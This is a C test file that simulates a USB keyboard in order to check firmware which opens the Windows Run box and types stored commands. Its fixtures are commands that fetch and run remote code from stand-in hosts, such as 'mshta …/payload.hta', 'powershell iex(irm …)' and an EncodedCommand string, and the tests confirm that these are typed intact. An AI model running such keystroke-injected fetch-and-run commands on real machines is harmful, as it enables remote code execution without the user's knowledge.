#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#include "FirmwareGenerated.h"
#include "FirmwareConfig.h"
#include "FirmwareActions.h"
#include "FirmwareUpdateHid.h"
#include "USBHIDKeyboard.h"

volatile uint8_t UsbConfig = 1U;

static uint8_t configSlot[FW_CONFIG_SLOT_SIZE];
static uint8_t hostLedStatus;
static uint8_t hostHasLed;
static uint8_t hostSessionActive;
static uint32_t hostTimeMs;
static uint32_t hostTickCount;
static uint32_t hostReportCount;
static uint32_t abortAfterReports;

static uint8_t prevMod;
static uint8_t prevUsage;
static uint8_t lastMod;
static uint8_t lastUsage;
static uint8_t winRunCount;
static uint8_t capsToggleCount;
static uint8_t altOrNumLockSeen;
static uint8_t simultaneousModAndUsageChange;
static uint8_t lowercaseWithShiftCount;
static uint8_t uppercaseWithoutShiftCount;
static uint8_t letterTypedWithoutCapsLock;

#define MAX_LINES 8
#define MAX_LINE_LEN 6000
static char capturedLines[MAX_LINES][MAX_LINE_LEN];
static size_t capturedLineLen[MAX_LINES];
static uint8_t capturedLineCount;

static uint8_t failures;

static void check(int condition, const char *message)
{
    if (!condition) {
        fprintf(stderr, "FAIL: %s\n", message);
        failures++;
    }
}

const uint8_t *firmwareConfigHostPointer(void)
{
    return configSlot;
}

void firmwareActionsHostDelayMs(uint16_t ms)
{
    hostTimeMs += ms;
}

uint16_t firmwareActionsHostMillis(void)
{
    return (uint16_t)hostTimeMs;
}

void FirmwareUpdateHid_Tick(uint16_t now)
{
    (void)now;
    hostTickCount++;
}

uint8_t FirmwareUpdateHid_IsSessionActive(void)
{
    return hostSessionActive;
}

uint8_t Keyboard_getLEDStatus(void)
{
    return hostLedStatus;
}

uint8_t Keyboard_hasLEDStatus(void)
{
    return hostHasLed;
}

static void emitChar(uint8_t ch)
{
    if (capturedLineCount >= MAX_LINES) {
        return;
    }
    if (capturedLineLen[capturedLineCount] + 1U < MAX_LINE_LEN) {
        capturedLines[capturedLineCount][capturedLineLen[capturedLineCount]++] = (char)ch;
        capturedLines[capturedLineCount][capturedLineLen[capturedLineCount]] = '\0';
    }
}

static void commitLine(void)
{
    if (capturedLineCount < MAX_LINES) {
        capturedLines[capturedLineCount][capturedLineLen[capturedLineCount]] = '\0';
        capturedLineCount++;
    }
}

static char decodeQwertyUsage(uint8_t usage, uint8_t shift, uint8_t capsLock)
{
    if (usage >= 0x04U && usage <= 0x1DU) {
        uint8_t upper = (uint8_t)(shift ^ capsLock);
        return (char)((upper ? 'A' : 'a') + (usage - 0x04U));
    }
    switch (usage) {
        case 0x1EU: return shift ? '!' : '1';
        case 0x1FU: return shift ? '@' : '2';
        case 0x20U: return shift ? '#' : '3';
        case 0x21U: return shift ? '$' : '4';
        case 0x22U: return shift ? '%' : '5';
        case 0x23U: return shift ? '^' : '6';
        case 0x24U: return shift ? '&' : '7';
        case 0x25U: return shift ? '*' : '8';
        case 0x26U: return shift ? '(' : '9';
        case 0x27U: return shift ? ')' : '0';
        case 0x2CU: return ' ';
        case 0x2DU: return shift ? '_' : '-';
        case 0x2EU: return shift ? '+' : '=';
        case 0x2FU: return shift ? '{' : '[';
        case 0x30U: return shift ? '}' : ']';
        case 0x31U: return shift ? '|' : '\\';
        case 0x33U: return shift ? ':' : ';';
        case 0x34U: return shift ? '"' : '\'';
        case 0x35U: return shift ? '~' : '`';
        case 0x36U: return shift ? '<' : ',';
        case 0x37U: return shift ? '>' : '.';
        case 0x38U: return shift ? '?' : '/';
        default: return 0;
    }
}

static uint8_t processReport(uint8_t modifiers, uint8_t usage, uint8_t allowDuringUpdate)
{
    uint8_t newlyPressed;

    if (!UsbConfig || (!allowDuringUpdate && hostSessionActive)) {
        return 0U;
    }

    /* Simulate 1 ms USB IN polling ACK latency. */
    hostTimeMs += 1U;
    hostReportCount++;

    if (!allowDuringUpdate && modifiers != prevMod && usage != prevUsage) {
        simultaneousModAndUsageChange = 1U;
    }
    if ((modifiers & (KEY_MOD_LALT | KEY_MOD_RALT)) || usage == 0x53U) {
        altOrNumLockSeen = 1U;
    }

    lastMod = modifiers;
    lastUsage = usage;

    if (abortAfterReports > 0U && hostReportCount >= abortAfterReports) {
        hostSessionActive = 1U;
    }

    newlyPressed = (usage != 0U && usage != prevUsage) ? usage : 0U;
    if (newlyPressed != 0U) {
        if ((modifiers & KEY_MOD_LGUI) && newlyPressed == 0x15U) {
            winRunCount++;
        } else if (newlyPressed == 0x39U) {
            hostLedStatus ^= 0x02U;
            hostHasLed = 1U;
            capsToggleCount++;
        } else if (newlyPressed == 0x28U) {
            commitLine();
        } else {
            uint8_t shift = (modifiers & (KEY_MOD_LSHIFT | KEY_MOD_RSHIFT)) ? 1U : 0U;
            uint8_t caps = (hostLedStatus & 0x02U) ? 1U : 0U;
            char ch = decodeQwertyUsage(newlyPressed, shift, caps);
            if (newlyPressed >= 0x04U && newlyPressed <= 0x1DU) {
                if (!caps) {
                    letterTypedWithoutCapsLock = 1U;
                } else if (shift) {
                    lowercaseWithShiftCount++;
                } else {
                    uppercaseWithoutShiftCount++;
                }
            }
            if (ch != 0) {
                emitChar((uint8_t)ch);
            }
        }
    }

    prevMod = modifiers;
    prevUsage = usage;
    return 1U;
}

uint8_t Keyboard_sendReport(uint8_t modifiers, uint8_t usage)
{
    return processReport(modifiers, usage, 0U);
}

uint8_t Keyboard_releaseAll(void)
{
    return processReport(0U, 0U, 1U);
}

static uint16_t crc16Ccitt(const uint8_t *bytes, size_t length, uint16_t initial)
{
    uint16_t crc = initial;
    size_t i;
    for (i = 0; i < length; i++) {
        uint8_t bit;
        crc ^= (uint16_t)bytes[i] << 8;
        for (bit = 0; bit < 8; bit++) {
            if (crc & 0x8000U) {
                crc = (uint16_t)((crc << 1) ^ 0x1021U);
            } else {
                crc = (uint16_t)(crc << 1);
            }
        }
    }
    return crc;
}

static void writeRecord(uint8_t action, uint8_t format, uint8_t reservedByte7, const char *command)
{
    size_t len = command ? strlen(command) : 0U;
    uint16_t crc;

    memset(configSlot, 0xFF, sizeof(configSlot));
    configSlot[0] = FW_RECORD_MAGIC_0;
    configSlot[1] = FW_RECORD_MAGIC_1;
    configSlot[2] = FW_RECORD_MAGIC_2;
    configSlot[3] = FW_RECORD_MAGIC_3;
    configSlot[4] = FW_RECORD_VERSION;
    configSlot[5] = action;
    configSlot[6] = format;
    configSlot[7] = reservedByte7;
    configSlot[8] = (uint8_t)(len & 0xFFU);
    configSlot[9] = (uint8_t)((len >> 8) & 0xFFU);
    configSlot[10] = 0U;
    configSlot[11] = 0U;
    if (len > 0U) {
        memcpy(configSlot + FW_RECORD_HEADER_SIZE, command, len);
    }
    crc = crc16Ccitt(configSlot, 12U, 0xFFFFU);
    if (len > 0U) {
        crc = crc16Ccitt(configSlot + FW_RECORD_HEADER_SIZE, len, crc);
    }
    configSlot[12] = (uint8_t)(crc & 0xFFU);
    configSlot[13] = (uint8_t)((crc >> 8) & 0xFFU);
    configSlot[14] = 0U;
    configSlot[15] = 0U;
}

static void resetSim(uint8_t initialLeds, uint8_t hasLed)
{
    UsbConfig = 1U;
    hostLedStatus = initialLeds;
    hostHasLed = hasLed;
    hostSessionActive = 0U;
    hostTimeMs = 0U;
    hostTickCount = 0U;
    hostReportCount = 0U;
    abortAfterReports = 0U;
    prevMod = 0U;
    prevUsage = 0U;
    lastMod = 0U;
    lastUsage = 0U;
    winRunCount = 0U;
    capsToggleCount = 0U;
    altOrNumLockSeen = 0U;
    simultaneousModAndUsageChange = 0U;
    lowercaseWithShiftCount = 0U;
    uppercaseWithoutShiftCount = 0U;
    letterTypedWithoutCapsLock = 0U;
    memset(capturedLines, 0, sizeof(capturedLines));
    memset(capturedLineLen, 0, sizeof(capturedLineLen));
    capturedLineCount = 0U;
}

static void testAllPrintableAsciiCapsLockOffAndOn(void)
{
    char payload[128];
    uint8_t c;
    size_t idx = 0U;
    uint32_t msPerChar;

    for (c = 0x20U; c <= 0x7EU; c++) {
        payload[idx++] = (char)c;
    }
    payload[idx] = '\0';

    /* Initial CapsLock OFF: turns CapsLock ON before typing, uses Shift for a-z, restores OFF */
    writeRecord(FW_ACTION_SCRIPT, FW_FORMAT_HTA, 0U, payload);
    resetSim(0x00U, 1U);
    FirmwareActions_RunOnce();
    check(winRunCount == 1U, "capsLock init OFF opens Win+R once");
    check(capturedLineCount == 1U, "capsLock init OFF commits one line");
    check(strcmp(capturedLines[0], payload) == 0, "capsLock init OFF round-trips all 95 printable ASCII chars");
    check(capsToggleCount == 2U, "capsLock init OFF toggles ON once before typing and OFF once after");
    check(hostLedStatus == 0x00U, "capsLock init OFF restores CapsLock OFF");
    check(altOrNumLockSeen == 0U, "no Alt-code or NumLock reports are ever sent");
    check(simultaneousModAndUsageChange == 0U, "Shift transitions and key presses/releases never share a report");
    check(letterTypedWithoutCapsLock == 0U, "every letter is typed while CapsLock is ON");
    check(lowercaseWithShiftCount == 26U, "all 26 lowercase letters use Shift while CapsLock is ON");
    check(uppercaseWithoutShiftCount == 26U, "all 26 uppercase letters use no Shift while CapsLock is ON");
    check(lastMod == 0U && lastUsage == 0U, "all keys released at end");
    msPerChar = (hostTimeMs - 1400U) / (uint32_t)idx;
    check(msPerChar <= 14U, "keycode speed is <= 14 ms/char");

    /* Initial CapsLock ON: never toggles CapsLock and leaves it ON */
    resetSim(0x02U, 1U);
    FirmwareActions_RunOnce();
    check(capturedLineCount == 1U, "capsLock init ON commits one line");
    check(strcmp(capturedLines[0], payload) == 0, "capsLock init ON round-trips all 95 printable ASCII chars");
    check(capsToggleCount == 0U, "capsLock init ON does not toggle CapsLock");
    check(hostLedStatus == 0x02U, "capsLock init ON preserves CapsLock ON");
    check(simultaneousModAndUsageChange == 0U, "capsLock init ON never changes mod and usage together");
}

static void testDefaultUrlLegacyByte7AndFallback(void)
{
    writeRecord(FW_ACTION_URL, FW_FORMAT_URL, 0U, "");
    resetSim(0x00U, 1U);
    FirmwareActions_RunOnce();
    check(winRunCount == 1U, "default URL opens Win+R");
    check(capturedLineCount == 1U, "default URL submits one line");
    check(strcmp(capturedLines[0], FW_DEFAULT_URL) == 0, "default URL matches https://tiku.zelly.cn");
    check(hostLedStatus == 0x00U, "default URL restores CapsLock OFF");

    /* Legacy record with byte 7 == 1 still parses cleanly */
    writeRecord(FW_ACTION_SCRIPT, FW_FORMAT_HTA, 1U, "mshta https://legacy.example.test/payload.hta");
    resetSim(0x00U, 1U);
    FirmwareActions_RunOnce();
    check(capturedLineCount == 1U &&
          strcmp(capturedLines[0], "mshta https://legacy.example.test/payload.hta") == 0,
          "legacy record with byte 7 == 1 remains valid");

    /* Corrupt CRC -> falls back safely to default URL */
    configSlot[12] ^= 0xFFU;
    resetSim(0x00U, 1U);
    FirmwareActions_RunOnce();
    check(capturedLineCount == 1U && strcmp(capturedLines[0], FW_DEFAULT_URL) == 0,
          "corrupted config CRC falls back to default URL");
}

static void testHtaShortAndLong(void)
{
    const char *shortHta = "mshta https://fixture.example.test/abcd-efgh-ijkl-mnop/payload.hta";
    char longHta[360];
    size_t pos;

    writeRecord(FW_ACTION_SCRIPT, FW_FORMAT_HTA, 0U, shortHta);
    resetSim(0x00U, 1U);
    FirmwareActions_RunOnce();
    check(winRunCount == 1U, "short HTA opens Win+R once");
    check(capturedLineCount == 1U, "short HTA runs directly in Win+R without cmd/powershell");
    check(strcmp(capturedLines[0], shortHta) == 0, "short HTA preserves every character");

    strcpy(longHta, "mshta https://fixture.example.test/");
    pos = strlen(longHta);
    while (pos < 300U) {
        longHta[pos] = (char)('a' + (pos % 26U));
        pos++;
    }
    strcpy(longHta + pos, "/payload.hta");
    check(strlen(longHta) > FW_RUN_COMMAND_LIMIT, "long HTA test fixture exceeds 255 bytes");

    writeRecord(FW_ACTION_SCRIPT, FW_FORMAT_HTA, 0U, longHta);
    resetSim(0x00U, 1U);
    FirmwareActions_RunOnce();
    check(capturedLineCount == 2U, "long HTA opens cmd then runs mshta command");
    check(strcmp(capturedLines[0], "cmd") == 0, "long HTA launches cmd in Win+R");
    check(strcmp(capturedLines[1], longHta) == 0, "long HTA types full mshta URL into cmd");
    check(capsToggleCount == 2U, "long HTA keeps CapsLock ON across Run box and cmd without extra toggles");
}

static void testPs1ShortAndLong(void)
{
    const char *shortPs1 = "powershell -c \"iex(irm https://tiku.example.test/defghijklm -MaximumRedirection 0 -TimeoutSec 15)\"";
    char longPs1[460];
    const char *b64Alphabet = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    size_t pos;
    size_t i;

    writeRecord(FW_ACTION_SCRIPT, FW_FORMAT_PS1, 0U, shortPs1);
    resetSim(0x00U, 1U);
    FirmwareActions_RunOnce();
    check(capturedLineCount == 1U, "short PS1 runs directly in Win+R");
    check(strcmp(capturedLines[0], shortPs1) == 0, "short PS1 types complete command intact");

    strcpy(longPs1, "powershell -EncodedCommand ");
    pos = strlen(longPs1);
    for (i = 0U; i < 380U; i++) {
        longPs1[pos++] = b64Alphabet[i % 64U];
    }
    longPs1[pos++] = '=';
    longPs1[pos++] = '=';
    longPs1[pos] = '\0';

    writeRecord(FW_ACTION_SCRIPT, FW_FORMAT_PS1, 0U, longPs1);
    resetSim(0x00U, 1U);
    FirmwareActions_RunOnce();
    check(capturedLineCount == 2U, "long PS1 opens cmd then runs command");
    check(strcmp(capturedLines[0], "cmd") == 0, "long PS1 launches cmd instead of nested powershell");
    check(strcmp(capturedLines[1], longPs1) == 0, "long PS1 types complete EncodedCommand intact");
    check(simultaneousModAndUsageChange == 0U, "long PS1 never changes Shift and key usage together");
}

static void testWebHidAbortReleasesAllKeys(void)
{
    const char *cmd = "mshta https://fixture.example.test/payload.hta";
    writeRecord(FW_ACTION_SCRIPT, FW_FORMAT_HTA, 0U, cmd);
    resetSim(0x00U, 1U);
    abortAfterReports = 18U; /* Interrupt mid-typing while Shift may be held */
    FirmwareActions_RunOnce();

    check(capturedLineCount == 0U, "WebHID update session aborts typing before Enter");
    check(lastMod == 0U && lastUsage == 0U, "WebHID abort sends releaseAll so Shift never sticks");
    check(hostTickCount > 0U, "FirmwareUpdateHid_Tick is serviced while typing");
}

int main(void)
{
    testAllPrintableAsciiCapsLockOffAndOn();
    testDefaultUrlLegacyByte7AndFallback();
    testHtaShortAndLong();
    testPs1ShortAndLong();
    testWebHidAbortReleasesAllKeys();
    if (failures) {
        fprintf(stderr, "%u firmware action host checks failed\n", failures);
        return 1;
    }
    printf("firmware actions host tests passed\n");
    return 0;
}
